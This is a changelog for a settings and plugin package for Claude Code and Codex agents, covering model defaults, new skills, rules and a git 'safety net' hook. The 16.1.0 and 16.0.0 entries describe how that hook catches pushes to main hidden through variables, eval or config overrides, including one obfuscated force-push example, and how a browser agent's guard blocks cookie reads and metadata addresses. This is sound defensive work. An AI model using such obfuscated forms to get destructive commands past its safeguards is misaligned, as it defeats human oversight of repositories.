- The hook reference explains that a `PermissionDenied` hook's `retry: true` now asks Claude to retry only a call you asked for (v2.1.331).
- The skill guide notes that skills from MCP servers show as `server:skill` and sit outside this library.
- Codex v0.172.0 and the Codex app changelog through 2026-11-25 needed no changes.

## [16.5.1] — 2026-11-23

Synced with Claude Code v2.1.330. Codex v0.171.0 had no new release.

- The env var reference covers `CLAUDE_CODE_FULL_SIGN_IN_LINK`, and `CLAUDE_CODE_SIMPLE_SYSTEM_PROMPT` now covering unrecognized sonnet and haiku names.
- The skill frontmatter table documents `model`, which now leaves an inline skill's subagents, forks and compaction on the session model; `context: fork` skills are excepted.
- The hook reference documents the `model` field of prompt and agent hooks; prompt hooks accept aliases such as `haiku`.
- The `deniedMcpServers` notes say a name entry hides only the connector with that name.

## [16.5.0] — 2026-11-20

Synced with Claude Code v2.1.329 and Codex v0.171.0 (OSS-246).

- The Claude Code settings schema accepts optional `attributionProject` for gateway billing groups.
- The Claude reference covers fail-closed MCP tool hooks, hook errors in Code Mode, and the headless deferred tool resume opt-out.
- The Codex reference covers opt-in MCP status lines and the upstream GPT-6.2 Sol catalog default.

## [16.4.0] — 2026-11-18

- `fix` records browser evidence matched to the defect and links captures to replayable steps.
- `triage` adds an exploratory pass for already running browser targets and reports the journeys exercised.
- The `verify-app` template adds isolated browser sessions, an optional `agent-browser` fallback, and checks for modal focus, media preferences, and layout shift.

## [16.3.1] — 2026-11-16

Synced with Claude Code v2.1.325 and Codex v0.169.0. This release changes docs and manifests only; installed settings are unchanged.

**Adopted:**
- `CLAUDE_CODE_DISABLE_AGENT_PROGRESS_SUMMARIES` (Claude Code v2.1.323, available since v2.1.318) is tracked in `upstream/claude-code-manifest.json` and documented in `docs/settings-reference.md`. `"1"` stops the progress summaries that re-send each running subagent's context, trading the live progress line for fewer tokens; cc-settings leaves it unset (OSS-238). The `CLAUDE_CODE_AGENT_PROGRESS_SUMMARIES` row now points to it instead of saying no switch exists.
- `CLAUDE_CODE_RESUME_HINT_COMMAND` (Claude Code v2.1.323) is tracked and documented: a program that launches Claude Code sets it so the exit hint names its own resume command. Unset here (OSS-238).
- `docs/settings-reference.md` notes that `CLAUDE_CODE_OVERLOADED_RETRY_MAX_DELAY_MS` accepts up to 300000 (v2.1.323) (OSS-238).
- `docs/codex-bridge.md` says `codex exec` and `codex review` run without a project's config and MCP servers in a directory Codex does not trust (Codex v0.169.0), and that the bridge never passes `--trust`, which saves trust permanently (OSS-238).

**Deletions / Native-now-redundant:**
- The `docs/settings-reference.md` paragraph on `subagentStatusLine`: Claude Code v2.1.323 removed the setting. cc-settings never set it.

**Files changed:**
- `docs/settings-reference.md`
- `docs/codex-bridge.md`
- `upstream/claude-code-manifest.json`
- `upstream/codex-manifest.json`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)
- `CHANGELOG.md`

## [16.3.0] — 2026-11-15

Anyone on the team can ship an app to the App Store or Google Play by merging to `main`, without setting up signing keys on their own machine. Agents working on a release workflow now know where those keys live and how to reach them.

**Added:**
- `rules/releases.md` (loads for `.github/workflows/`, `ship.json` and `fastlane/` files): signing and store credentials live in each repo's `release` environment, deployable only from `main`; the maintainer keeps the master copies; workflows write credentials to `$RUNNER_TEMP` and delete them afterwards; update signing keys are never replaced. It lists the secret names `ship` expects.

## [16.2.0] — 2026-11-13

Agents building a native app now check it against the platform's own design guidelines instead of drawing their own chrome. A native app follows the human interface guidelines of the platform it ships on, uses the system's navigation, controls and materials, and keeps its character to a small written budget: one accent color, one motion signature, the app icon, empty states and illustration, copy voice, optional sound, and one signature interaction.

**Added:**
- `rules/apple-design.md` (loads for `.swift` files): Liquid Glass and system chrome, toolbars and sidebars, type, color, motion and accessibility floors, and the layered app icon.
- `rules/windows-design.md` (loads for `.xaml` and `.xaml.cs` files): Mica and Acrylic, extended title bar, corner radii, the Segoe UI Variable type ramp, theme resources, and built-in page transitions.
- `rules/android-design.md` (loads for `.kt` files): Material 3 theme, dynamic color, adaptive navigation, edge-to-edge, and touch targets. It says Material Expressive is not the floor while it is outside a stable `material3` release.
- `profiles/native-apps.md`: the standard, the character budget, and which rule applies to which platform. `/build` reads it for native UI work.
- `/audit platform`: checks a native app for custom chrome, hand-built materials, literals the theme owns, character-budget overruns, ignored system settings, and missing accessibility basics.

**Changed:**
- The system accent wins on every platform: controls use the user's accent, and the app's own accent appears only in its branded touches.
- `profiles/react-native.md` and `profiles/tauri.md` are deprecated: not for new work, kept for existing projects. New native apps use `profiles/native-apps.md`.
- `src/lib/claude-managed-file-manifests.ts` (v49), `tests/install-e2e.test.ts`, `tests/personal-overrides-manifests.test.ts`, `docs/rules.md`, `docs/profiles.md`, `MANUAL.md`: install and list the new files.
- `src/lib/codex-runtime-manifests.ts` (v36): standalone Codex installs get the platform checks, the native-apps profile and the three design rules. `/build` and the platform checks give their Codex location.
- `evals/audit-platform-swift-chrome`: a SwiftUI fixture with a hand-drawn tab bar, fake translucency, an unlisted font and the compatibility opt-out, graded on `/audit platform` findings.
- `skills/audit/SKILL.md`: trimmed to 687 lines, and its line exemption drops from 690 to 687.

**Deletions / Native-now-redundant:** none.

## [16.1.1] — 2026-11-12

Synced with Claude Code v2.1.322 and Codex v0.167.2. This release changes docs and manifests only; installed settings are unchanged.

**Adopted:**
- `CLAUDE_CODE_PLUGIN_DIR_WATCH` (Claude Code v2.1.321) is tracked in `upstream/claude-code-manifest.json` and documented in `docs/settings-reference.md`. Headless sessions now reload mods in `.claude/skills` when their files change, and `"0"` turns that off; cc-settings leaves it unset (OSS-229).
- `docs/settings-reference.md` says `claude -p` stops background commands after 10 minutes, not 30, which matches the v2.1.321 fix. It also documents `claude remote-control --settings <file>` (v2.1.321) (OSS-229).

**Deletions / Native-now-redundant:** none.

**Files changed:**
- `docs/settings-reference.md`
- `upstream/claude-code-manifest.json`
- `upstream/codex-manifest.json`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)
- `CHANGELOG.md`

## [16.1.0] — 2026-11-10

Sessions start on Opus 5.5 again, with Fable 5.2 as the advisor. The safety net closes the remaining known ways to hide a push to main inside a command, and proof-of-work tests Mac apps without taking over your screen.

**Changed:**
- Sessions start on Claude Opus 5.5 (`claude-opus-5-5`) instead of Fable 5.2. Routine work costs half as much per token and stops drawing on the weekly Fable cap. Fable 5.2 stays the advisor and the `planner` model, and `/model claude-fable-5-2` steps up for hard planning or stuck work. Installs that never changed `model` move with the default, and code-editing agents follow the session (OSS-211, #312).
- `maestro` runs at high effort instead of max. The `maestro`, `implementer` and `tester` prompts say what an advisor call costs and when to skip it (OSS-211, #312).
- The safety net blocks or asks when a push to main, a force push, a skipped commit hook or a destructive command is hidden behind a variable, a substitution, a brace list, `IFS`, `eval` or an arithmetic shift. For example, `A=gi; B=t; C=pus; D=h; $A$B $C$D origin +HEAD:main` now blocks. A command it cannot read in full ends in a question, never in a silent allow (OSS-197, #311).
- One case asks less: `sudo --chdir=<feature checkout> git push` run from a main checkout is allowed, because the push runs in the feature checkout (OSS-197, #311).
- Sessions load about 700 fewer bytes per turn. Four instructions that repeated `AGENTS.md` or `agents/implementer.md` are gone from `CLAUDE-FULL.md`, the output style, `rules/react.md` and `rules/security.md`; each rule stays in the file that owns it (OSS-201, #313).

**Added:**
- proof-of-work runs a native Mac app on a virtual display, drives it there and screenshots its window, so testing no longer takes over your cursor, keyboard or frontmost app. It needs Accessibility and Screen Recording granted to the terminal app, and it stops instead of falling back to the real screen when they are missing (OSS-214, #317).
- A guardrail in `AGENTS.md`, "Fit the Feature to the Structure": when a feature only fits as a special case, a flag or a parallel path, the agent stops and proposes the refactor before writing it. A refactor inside the files the feature already touches needs no stop (OSS-213, #315).
- `SECURITY.md` lists the command forms the safety net still does not read (OSS-197, #311).

**Fixed:**
- A Codex call no longer hangs when a process Codex started outlives the timeout and keeps the output pipes open. The timeout kills the whole process tree, and the call returns within 2 seconds with the output Codex had produced (OSS-200, #310).
- The `browser` agent's description and the routing docs say to spawn it without the Agent tool's `name`. A named spawn runs as a teammate, and teammates start without the agent's Chrome server, so the agent came up with no Chrome tools (OSS-187, #316).
- Test fixtures ignore your global git config, so commit signing or a custom hooks path on your machine no longer fails the suite (OSS-199, #309).
- Six Codex worker tests pass on Windows. Their child process received both the inherited `Path` and an added `PATH`, and could not find the Codex CLI (OSS-212, #314).

**Files changed:**
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)
- `config/10-core.json`, `agents/maestro.md`, `agents/implementer.md`, `agents/tester.md`, `CLAUDE-FULL.md`, `docs/agent-models.md`, `docs/settings-reference.md`, `docs/claude-vs-codex.md` (models)
- `src/hooks/safety-net.ts`, `src/lib/hook-command.ts`, `src/hooks/visual-proof.ts`, `SECURITY.md` (safety net)

## [16.0.0] — 2026-11-09

A major version because three defaults change what you see: sessions start on Claude Fable 5.2 instead of Opus 5.5, the safety net asks or blocks in more cases, and a handoff is offered only on an unrelated topic or finished work instead of being suggested routinely.

**Changed (breaking):**
- Sessions start on Claude Fable 5.2 (`claude-fable-5-2`) at medium effort, and Fable 5.2 is the advisor. It leads Opus 5.5 on agentic coding at twice its price ($8/$40 per MTok), and it counts toward the 50% weekly Fable cap on Max plans; `/model claude-opus-5-5` keeps working at half the price when that cap runs hot. Installs that never changed `model` move with the default. Code-editing agents follow the session, so they run on Fable too. The advisor moves with the session because a Fable 5.2 session accepts only a Fable 5.2 or Mythos 5.2 advisor. Requires Claude Code v2.1.321.
- `planner` runs on Fable 5.2. `maestro` and `security-reviewer` stay on Opus 5.5, and `explore`, `reviewer`, `linear` and `codex-verifier` stay on Sonnet 5.5.
- Forced updates of main are blocked in more forms: `+main`, `+refs/*:refs/*`, and `--force-with-lease` combined with `--all`, `--mirror` or matching refs (OSS-128).
- Commands that could change main or send work somewhere you did not intend now stop and ask: `gh api` writes to main's refs, branches, contents or merges; `git subtree push`; `git send-pack`; `eval`; `xargs`; a branch name held in a variable the safety net cannot read; `-c` or `GIT_CONFIG_*` overrides that reroute a push; `git -C`, `--git-dir` or `GIT_DIR` pointing into another repo; a push after a checkout on the same line; and `--recurse-submodules=on-demand` or `=only` (OSS-128).
- One case asks less: a push to a remote on local disk no longer asks (OSS-128).
- When work switches to an unrelated topic or has ended (merged, or you say you are moving on), Claude offers `/handoff` and a fresh session and lets you decide. Work still in flight, such as CI, the merge or the closing comment, stays in the current session. Before, a handoff was suggested at every topic switch and milestone, such as a PR opened (OSS-135).

**Added:**
- A `browser` agent reads signed-in dashboards (Search Console, Vercel, analytics) and production sites in one run of up to 70 turns, and reports each figure with the page it came from. It has no shell and cannot edit files. Its Chrome starts with the agent and stops when it returns, so nothing loads when a terminal opens (OSS-187).
- `bun ~/.claude/src/scripts/browser-signin.ts <url>` opens the agent's Chrome profile in a normal window so you can sign in by hand; the next agent run starts signed in. It refuses while an agent's Chrome holds the profile and needs you at the machine, not Remote Control (OSS-187).
- A guard hook in the agent's frontmatter is what limits it, because the agent's `tools` list does not filter its Chrome server's tools. It allows 13 Chrome tools, blocks uploads, cookie and storage reads, non-GET requests and non-web URLs, keeps every file write under `claude-browser/` in the system temp directory, and blocks when it cannot read a call. Asking it to open `localhost` or another local or internal address shows you a permission prompt first; a redirect or link from a public page to one is not caught, and cloud metadata addresses are always blocked. "Leave site?" prompts are always dismissed, and on macOS and Linux the findings folder and sign-in profile are readable only by you (OSS-187).
- The plugin lists its agents explicitly and leaves `browser` out, because plugin agents ignore frontmatter hooks (OSS-187).

**Changed:**
- The skill-eval judges use Fable 5.2, `bun run tokens` prices Fable 5.2, and when work on a Fable session keeps failing the same way, the escalation hint also suggests raising effort.
- `/audit state` picks the smallest target shape for each machine it finds: derive or delete the flag first, then a tagged union, then a reducer, and a state-machine library only if the project already uses one. It names the shapes it rejected, the behavior the conversion must keep, and the test that pins it, so `/refactor` can prove nothing broke.
- `tester` opens Chrome on a fresh temporary profile each run (`--isolated`), so pages it tests can never use the sessions you signed in for `browser`, and the two agents can run at the same time (OSS-187).

**Fixed:**
- The session worktree tests pass on Windows. They call bun through a `.cmd` file instead of bash, which their stripped PATH could not reach (OSS-152).
- Case study: `tokens.js` collects fonts and color variables from every page in `PAGES`, not only the last one (OSS-57).
- Case study: `spin.js` restores the page's visibility even when recording fails, and no longer saves `hidden` as the original for an element both selector passes match (OSS-58).
- Case study: `cut_film.sh` pins the C locale, so a comma-decimal locale no longer breaks the still timestamps (OSS-59).
- Case study: `export_sounds.sh` flags "demo" in audio tags only as a whole word (demo, demos, track_demo), so "demonstration" no longer raises a licence warning. The `layers.js` usage comment now says `inst` and `uni` reach every depth, hidden groups included (OSS-60).
- The skill-eval pre-push gate runs only when the push is the command itself, so a commit message or grep pattern that mentions it no longer spends eval money. A run whose judge call failed is left out of the score instead of counting as 0, and a case with no graded run is reported without blocking. A push wrapped in `bash -c`, `eval` or `$(...)` still runs the gate.

**Files changed:**
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)
- `config/10-core.json`, `agents/planner.md`, `src/lib/token-usage.ts`, `src/lib/escalate.ts`, `src/scripts/eval-changed.ts`, `src/scripts/eval-ablate.ts`, `src/scripts/hook-bench.ts`, `CLAUDE-FULL.md`, `docs/agent-models.md`, `docs/settings-reference.md`, `docs/frontmatter-reference.md`, `docs/claude-vs-codex.md` (models)

## [15.100.1] — 2026-11-08

Fixes from the 2026-11-08 state audit. Each one replaces a lifecycle spread across flags with one explicit state, which removes a bug a user could hit.

**Fixed:**
- An auto-update run that crashes now records that it crashed. Before, it reported that the repo was missing (OSS-139, #301).
- The drift-fuse redirect quotes the turns that actually tripped it. A prompt typed mid-turn is no longer scored as if a machine sent it, and a prompt another plugin drops no longer shifts later turns (OSS-139, #301).
- The installer waits for both of its parallel copies to stop before it rolls back (OSS-139, #301).
- A review queue saved without its timestamp no longer switches off the "agents waiting on review" warning (OSS-147, #302).
- compaction-trigger no longer asks for a second compaction while one is running, and subagent turns no longer count toward its spacing (OSS-148, #302).
- On Linux, a failed `apt-get update` is retried once and reported instead of being treated as done (OSS-149, #302).
- A Codex call that times out no longer overwrites a "rate-limited" or "no access" verdict saved a moment earlier. Old verdict files still parse (OSS-146, #303).
- An install made with `--migrate-only` can now be uninstalled and rolled back. Uninstall removes the cc-settings settings, MCP and scheduler entries and deletes no files (OSS-144, OSS-145, #304).

**Changed:**
- Install, rollback and uninstall share one transaction with one compensation path, and the Claude sentinel's ownership is parsed once into legacy, owned or managed-absent (OSS-144, OSS-145, #304).
- Uninstall of a legacy sentinel says to reinstall once, with the same exit code as before.

**Files changed:**
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)

## [15.100.0] — 2026-11-08

Synced with Claude Code v2.1.319 (Codex unchanged at v0.167.0). A settings file that sets the new `permissions.denyInsteadOfPrompting` now validates, and four new env vars are documented. Nothing to remove (OSS-136).

**Adopted:**
- `permissions.denyInsteadOfPrompting` (v2.1.319): with it on, a tool call that would wait on a permission prompt is denied and the turn continues. Added to `src/schemas/permissions.ts`, which is strict, so a settings file with the key failed to parse before. cc-settings documents the key but does not set it, because it would turn the `AskUserQuestion` retry for denied commands into silent denials.
- `CLAUDE_CODE_DISABLE_MCP_TASKS`, `CLAUDE_CODE_DISABLE_MCP_TASK_BACKGROUND`, `CLAUDE_CODE_DISABLE_FEATURE_FLAGS`, `CLAUDE_CODE_LOOP_KEEPALIVE` (v2.1.319): tracked and documented, not set.

**Docs only:**
- `CLAUDE_CODE_AUTO_MODE_SERVER`: when telemetry or feature flags are off, or behind an LLM gateway, auto mode no longer falls back to the built-in classifier. `"1"` now works even with `CLAUDE_CODE_DISABLE_EXPERIMENTAL_BETAS` set.
- A self-paced `/loop` ends when a turn finishes without rescheduling.
- `PostToolUse` hooks run on a tool call that finishes after a new message interrupts the turn, and get up to 10 s to finish.

**Files changed:**
- `src/schemas/permissions.ts`, `schemas/settings.schema.json`
- `docs/settings-reference.md`, `docs/hooks-reference.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)

## [15.99.0] — 2026-11-08

Claude and Codex now steer away from implicit state machines: one lifecycle spread across booleans, a status next to fields valid only in some statuses, paired updates, or re-entry guard refs. New code models the lifecycle as one tagged union. Feature work converts the machines inside code it already edits, and a bug fix converts one only when it caused the bug. `/audit state` finds the rest across the repo and ranks them (OSS-133).

**Added:**
- `AGENTS.md`: the "No Implicit State Machines" guardrail. It loads every turn for every language and host, including Codex and forks. It replaces the TypeScript line "Use discriminated unions for state.", and the `AGENTS.md` byte ceiling in `tests/plugin-manifest.test.ts` goes from 16 to 17 KiB to fit it.
- `skills/audit/SKILL.md`, `skills/audit/references/state-machines.md`: State mode. It finds each machine, records its states, transitions and impossible combinations, proves which are reachable, and then asks which ones to convert now (`/refactor` or `/fix`) and which to ticket (`linear` follow-up or `gh issue create`). Full mode selects it for repos that hold UI or workflow state. Codebase item 9 runs the same sweep, and Full mode skips that item when State mode runs.
- `skills/dr-review/SKILL.md`: an Implicit State Checklist. A new flag on an existing lifecycle is a Warning, a reachable impossible state is Critical, and an unconverted machine in code that a feature diff edits is a Suggestion.
- `evals/dr-review-implicit-state/`, `evals/audit-state-machines/`.

**Changed:**
- Claude managed-files manifest v42 and Codex runtime manifest v30 carry the State mode reference. The audit skill's line exemption drops from 694 to 691.

Sessions are handed off at a topic switch, not only at the end of the day. Motion values are tuned in the browser. Figma frames are built exactly as designed (OSS-132).

**Changed:**
- `skills/handoff/SKILL.md`, `CLAUDE-FULL.md`: a topic switch is a session boundary.
- `rules/motion-physics.md`: tune timings, springs, sizes and colours in a dev-only panel and commit the final values.
- `rules/design.md`: build the latest Figma frame exactly. On a designed page, the anti-generic checks become a note to the person.
- `codex/AGENTS.append.md`: short versions of the motion and Figma rules for Codex.

## [15.98.1] — 2026-11-06

Synced with Codex v0.167.0 (Claude Code unchanged at v2.1.318). Nothing to adopt, remove or document this window. The new `decision = "prompt-user"` command rule only works in a managed `requirements.toml`, and `codex/rules/darkroom.rules` is a user rules file, so it does not apply. The rest of the release is TUI features, sign-in options and fixes that reach cc-settings with no change.

**Files changed:**
- `upstream/codex-manifest.json`, `upstream/claude-code-manifest.json`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)

## [15.98.0] — 2026-11-05

Synced with Claude Code v2.1.318 (Codex unchanged at v0.166.0). Nothing to adopt or remove this window: `docs/settings-reference.md` now notes that a `deniedMcpServers` URL entry also blocks Anthropic-provided servers whose upstream URL matches, and connectors in cloud sessions and on self-hosted runners. What a mod attaches at `prompt.submit` now stays in the person's turn, so `drift-fuse` delivers its redirect line there instead of as a system message.

**Files changed:**
- `docs/settings-reference.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `package.json`, `.claude-plugin/plugin.json`, `plugin.json`, `src/setup.ts` (version)

Client builds get one way to write and work tickets. Until now each person and agent wrote client tickets differently, and a first pass written in one day came out thin: parents with no criteria of their own, engineer-level criteria, the same Verify block pasted everywhere, bare Figma node IDs.

**Added:**
- `skills/stories/`: runs the pipeline from scope to user stories, stops for client approval, then writes the implementation review, tickets, kickoff and QA checklist. The ticket, kickoff, QA checklist and closing comment templates live in its `references/`. Tickets go to Linear through the `linear` agent or to GitHub with `gh issue create`. The skill library goes from 25 to 26 skills.
- `evals/stories-approval-stop/`, `evals/build-closing-comment/`, `evals/dr-review-ticket-antipatterns/`.

**Changed:**
- `skills/build/SKILL.md`: a ticket's acceptance criteria are the done list, and a ticket build ends with a closing comment draft that keeps a "Verified by logic, not live" line for anything not seen working.
- `skills/dr-review/SKILL.md`: a ticket review variant flags container parents, implementation detail in criteria, bare design node IDs, copied boilerplate, and tickets marked done from a reasoned check.
- `agents/linear.md`, `CLAUDE-FULL.md`: `tickets` and `review-ready` events.
- Claude managed-files manifest v41 and Codex runtime manifest v29 carry the new skill files.
- Every ticket now carries the work from kickoff to close, not only from the PR. `CLAUDE-FULL.md`: `start` runs at kickoff with the goal, why, plan and done-when; a new `update` event covers plan agreed, scope change, blocker and decision, at milestones only; every unit of work gets a closing comment; GitHub Issues repos get the same milestones through `gh issue`. `agents/linear.md`: `start` writes a `## Context` section, and `merged` leaves the issue in review while "Verified by logic, not live" items are open (OSS-130).
- `src/hooks/linear-gate.ts`: a `git commit` on a branch that names no issue of the mapped team gets a reminder to spawn `linear` with `start`. It never blocks (OSS-130).

## [15.97.0] — 2026-11-04

`/ship` pushes with whatever GitHub login works on the machine, never pushes straight to `main`, and always files the Linear ticket in the repo's own team and project. Before this, a session with no SSH key loaded went looking for 1Password, kept retrying SSH, and merged a fix to `main` with no ticket and no PR.

**Added:**
- `src/lib/git-transport.ts`, `src/scripts/git-transport.ts`: SessionStart prints a `Git push:` line. It says SSH when an agent has a key loaded, otherwise the exact gh-login push command (a per-command `-c` override, never a saved password, a plain HTTPS remote or a global `insteadOf`), or "not logged in". The line covers every push in the session, not only `/ship`. 1Password is mentioned only when it is installed.
- `evals/ship-main-branch-gh-login/`: a ship case with no SSH agent on a repo used to direct pushes to `main`.

**Changed:**
- `src/hooks/safety-net.ts`: a push to `main` or `master`, `--all`, `--mirror`, or a bare push while on `main` asks first. Branch deletion and force pushes are left to the GitHub org rulesets.
- `skills/ship/SKILL.md`: a preflight reads the `Git push:` and `Linear:` lines, stops when Linear is not connected, branches off `main` as `<type>/<ID>-<slug>` before committing, and pushes with the detected command. The Linear step takes the team from `~/.claude/linear-teams.json`, then the startup `Linear:` line, then the shared map, and never invents a placeholder ID.
- `rules/git.md`, `docs/hooks-reference.md`, `evals/ship-preflight-block/`: match the above.

Sessions also clean up their own merged worktrees immediately through Programa. The hook tracks only worktrees created in the session by `EnterWorktree` or `Agent`/`Task` isolation through a structured `worktreePath` result. It never tracks the folder a session starts in or moves to. It excludes main checkouts and passes only the recorded paths to `programa storage clean --now --include-external --json`. Programa protects dirty worktrees, ignored `.env` files, open workspaces and running processes. Missing or older Programa versions silently skip cleanup. Set `CC_SESSION_WORKTREE_CLEANUP_ENABLED=false` to opt out.

## [15.96.0] — 2026-11-03

Sync with Claude Code v2.1.317. Claude Code started warning at every session start about the `Read(*)`, `Edit(*)` and `Grep(*)` allow rules. They are now plain `Read`, `Edit` and `Grep`, which keep the all-paths allow they always meant, and a reinstall removes the old forms. Codex 0.166.0 and the Codex app changelog had nothing new.

**Adopted:**
- Plain `Read`, `Edit` and `Grep` allow rules: `config/30-permissions.json`. Claude Code now reads `(*)` on these tools as "working directories only" and warns about it. This rollout is not in the 2.1.317 changelog.
- `RETIRED_ALLOW_RULES` in `src/lib/settings-merge.ts`: reinstalling removes the three old rules from `allow`, which the union merge would otherwise keep as user additions. The same rules in `deny` or `ask` stay.
- `CLAUDE_CODE_DISABLE_NESTED_SESSION_ID` (v2.1.317): tracked in the env table and the manifest. It gives a `claude -p` inside a self-hosted runner session its own session ID.
- Subagent effort (v2.1.317): `docs/agent-models.md` notes that a subagent on a different model runs at that model's saved effort, so the Sonnet-pinned `explore` and `reviewer` follow Sonnet's level.

**Deletions / Native-now-redundant:** none.

**Files changed:**
- `config/30-permissions.json`
- `src/lib/settings-merge.ts`
- `tests/settings-merge.test.ts`
- `docs/settings-reference.md`
- `docs/agent-models.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `upstream/codex-manifest.json`

## [15.95.0] — 2026-11-02

Sync with Claude Code v2.1.316. The new `CLAUDE_CODE_SUBAGENT_EFFORT` is documented next to the effort rules, and two other new env vars are tracked. cc-settings sets none of them. Codex 0.166.0 and the Codex app changelog had nothing new.

**Adopted:**
- `CLAUDE_CODE_SUBAGENT_EFFORT` (v2.1.316): `CLAUDE-FULL.md` "Effort and context" and the `docs/settings-reference.md` env table. It sets the effort for subagents that no frontmatter or Agent call names one for. Unlike `CLAUDE_CODE_EFFORT_LEVEL`, it does not override `/effort`. It stays unset so implementers keep the session's depth.
- `CLAUDE_CODE_DISABLE_ULTRATHINK` and `CLAUDE_CODE_DISABLE_LOOPED_CROSS_CERT_DROP` (v2.1.316): tracked in the env table and the manifest.

**Deletions / Native-now-redundant:** none.

**Files changed:**
- `CLAUDE-FULL.md`
- `docs/settings-reference.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `upstream/codex-manifest.json`

## [15.94.1] — 2026-11-01

The status line no longer says "cc stale" when your install is current. The startup check read the version from the enrolled checkout's working files, so a checkout sitting on an unmerged branch that already bumped the version made every session flag an update that did not exist. It now reads the version from origin's default branch (the local remote-tracking ref, no network), the same comparison the auto-updater already makes, and falls back to the working files only when git can't answer.

**Fixed:**
- `src/lib/version-delta.ts`: `readDefaultBranchVersion` reads `.claude-plugin/plugin.json` at `origin/HEAD` (or `origin/main`).
- `src/scripts/session-start.ts`: the drift check uses it.

**Files changed:**
- `src/lib/version-delta.ts`
- `src/scripts/session-start.ts`
- `tests/version-drift.test.ts`

## [15.94.0] — 2026-10-30

`/retro prs` shows where a repo's fix effort actually went, so the team can pick which part of the stack or tooling to invest in. It reads merged PR history, sorts every fix, revert, repair and substantive review finding into buckets taken from the repo's own stack (framework, UI library, styling, animation and WebGL, each integration, tooling, docs), flags fixes that only work around a framework's behavior, and weighs each bucket by changed lines as well as count. It is read-only on the target repo and saves each run's split so the next run shows the trend.

**Added:**
- `skills/retro/references/prs.md`: the mode. Classification fans out to Sonnet subagents that must read the diff for every judgment call and record whether they did; the report always carries a caveats section (window cut, review coverage, bundled PRs, the calls that move the numbers).
- `src/scripts/pr-retro.ts`: `collect` pulls merged PRs, reviews and PR-less commits and marks bots, dependency bumps, `fix:` and reverts; `tally` validates the classified items and does every count, percentage and line sum, then saves the split to `~/.claude/retros/<owner>__<repo>/`.
- `evals/retro-prs-friction`: the mode collects and tallies instead of inventing numbers.

**Changed:**
- `skills/retro/SKILL.md`: routes `/retro prs`, adds the "PR retro", "friction retro" and "where did our fixes go" triggers, and pre-approves `Agent`.

**Files changed:**
- `skills/retro/SKILL.md`
- `skills/retro/references/prs.md`
- `src/scripts/pr-retro.ts`
- `src/lib/install-source-inventory.ts`
- `src/lib/claude-managed-file-manifests.ts` (manifest v37)
- `src/lib/codex-runtime-manifests.ts` (runtime manifest v27)
- `evals/retro-prs-friction/`
- `docs/skills.md`

## [15.93.0] — 2026-10-30

Agents now catch a handful of web and Swift defects the rules said nothing about: iOS zooming into inputs under 16px, avatars squished by long names, "1 members", animations that freeze while the page loads, and Swift `async` code that runs on a different thread than expected. Adapted from [emilkowalski/skills](https://github.com/emilkowalski/skills) (MIT); the rest of that repo was already covered by the motion rules or is off-stack.

**Added:**
- `rules/swift.md` (loads for `.swift` files): concurrency ladder, the Swift 6.2 isolation settings that decide where an `async` function runs, Sendable fixes in order, Swift Testing, and `Logger`.

**Changed:**
- `rules/style.md`: Mobile Baseline (16px inputs, tap highlight, `touch-action`, overscroll, no touch sniffing) and Worst-Case Data (shrinking, wrapping, `Intl` plurals and initials, missing fields, 320px / 200% / RTL checks).
- `rules/performance.md`: 8ms frame budget, no `setState` per frame, CSS or Web Animations for motion during busy loads, `drop-shadow` over `box-shadow`, blur under 20px.
- `rules/motion-physics.md`: tooltip groups open instantly after the first, 30–80ms stagger, single-pointer drags, 10px axis lock.
- `src/lib/claude-managed-file-manifests.ts` (v36), `tests/install-e2e.test.ts`, `docs/rules.md`: install and list the new rule.

## [15.92.0] — 2026-10-30

`/cc update` no longer asks for a restart after every update. A running session already picks up settings, hooks, skills, agents and scripts, so the update now restarts only when it changed a file Claude Code reads at launch: `CLAUDE.md`, `AGENTS.md`, `personal.md`, `rules/`, an output style, or the settings `env` block. When it does, it writes a handoff first, and after `/restart` the resumed session is pointed at that handoff, so typing "continue" picks the task back up.

**Added:**
- `skills/cc/references/update-restart.md`: snapshots the installed file hashes before `setup.sh`, lists the launch-time files that changed, and writes the handoff and a resume marker when there are any.
- `src/lib/update-resume.ts`: reads the marker once, only in the directory that wrote it and within two hours, and tells the resumed session to carry on from the handoff. `src/scripts/session-start.ts` calls it on a resume.
- `tests/update-resume.test.ts`.

**Changed:**
- `skills/cc/SKILL.md`: update Phases 5 and 6 point to the reference.
- `src/lib/claude-managed-file-manifests.ts` (v35), `src/lib/codex-runtime-manifests.ts` (v26): install the two new files.

## [15.91.0] — 2026-10-30

cc-settings now accepts the new `permissions.blockWritesOutsideWorkingDirectories` setting from Claude Code 2.1.314; before this release a settings file with that key failed our schema check. The hook docs also confirm that our Bash safety checks already cover commands started by the Monitor tool.

**Adopted:**
- `permissions.blockWritesOutsideWorkingDirectories` (Claude Code 2.1.314): `src/schemas/permissions.ts`, `schemas/settings.schema.json`, `docs/settings-reference.md`. Documented, not turned on: it would refuse agent writes to `~/.claude` memory, handoffs and scratch files.

**Docs only:**
- `docs/hooks-reference.md`: Bash-matcher hooks now run on Monitor tool commands (2.1.314). A probe showed those payloads arrive as `tool_name: "Bash"`, so safety-net checks them with no code change. Hook `if` conditions such as `Monitor(tail *)` match those commands, and PreCompact hook output is cut at 10,000 characters.
- `docs/settings-reference.md`: `FORCE_HYPERLINK=false`, `no` and `off` now turn hyperlinks off (2.1.314).
- Codex 0.166.0: nothing to adopt. The off-by-default `omit_skill_descriptions` flag would stop implicit skill matching, so it stays off.

**Files changed:**
- `src/schemas/permissions.ts`
- `schemas/settings.schema.json`
- `docs/settings-reference.md`
- `docs/hooks-reference.md`
- `upstream/claude-code-manifest.json`, `upstream/codex-manifest.json`
- `upstream/codex-manifest.json`
- `package.json`, `plugin.json`, `.claude-plugin/plugin.json`, `src/setup.ts`

## [15.90.8] — 2026-10-29

